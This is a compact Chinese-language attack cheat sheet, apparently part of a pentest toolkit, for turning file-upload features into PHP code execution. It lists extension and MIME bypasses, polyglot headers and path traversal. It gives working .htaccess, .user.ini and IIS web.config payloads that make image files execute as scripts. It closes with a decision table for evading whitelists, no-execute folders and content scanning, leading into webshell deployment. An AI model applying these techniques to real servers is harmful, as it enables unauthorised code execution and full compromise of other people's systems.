# 上传解析链

一次只改一个变量，逐层记录：

| 层 | 变量 | 试法 |
| --- | --- | --- |
| 扩展名 | `.php` `.php5` `.phtml` `.phar` `.php7` | 大写、双扩展、尾点、分号截断（`a.php;.jpg`） |
| Content-Type | `image/jpeg` `text/plain` | 与扩展名解耦测试 |
| 文件头 | GIF89a / PNG 头 / ZIP 头 | polyglot |
| 路径 | `../`、Unicode 归一化、双重编码 | 落点是否可控 |
| 配置 | `.htaccess` `.user.ini` `web.config` | 上传后能否被解析 |
| 解析器 | Nginx+PHP-FPM、Apache、IIS | 各解析规则不同 |

## 常见配置

```apache
# .htaccess
AddType application/x-httpd-php .jpg
SetHandler application/x-httpd-php
php_value auto_prepend_file /tmp/x
```

```ini
; .user.ini（PHP-FPM）
auto_prepend_file=/tmp/x
```

```xml
<!-- web.config（IIS） -->
<add name="x" path="*.jpg" verb="*" modules="IsapiModule" scriptProcessor="C:\php\php-cgi.exe" />
```

## 判定

- 落点可访问 + 解析执行（返回命令输出或 `phpinfo`）= 命中
- 只返回源码 = 未解析，继续找配置或换扩展名
- 被内容检测拦：先过文件头与图片完整性校验，再谈执行

## 复现三件套

```text
1. 上传请求原文（含文件名、Content-Type、内容前 16 字节）
2. 落点 URL 与访问结果
3. 解析证据（命令回显 / 函数输出 / 日志行）
```

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 扩展名白名单 | 找二次解析点：图片处理库、PDF 生成、日志包含 |
| 上传目录禁执行 | 转 `rift-access` 的路径穿越，或 `rift-webshell` 的落地层 |
| 文件名被重写 | 看重写规则是否保留扩展名，或利用元数据字段 |
| 全量内容检测 | 拆文件：先传合法图片，再用配置或包含链加载 |
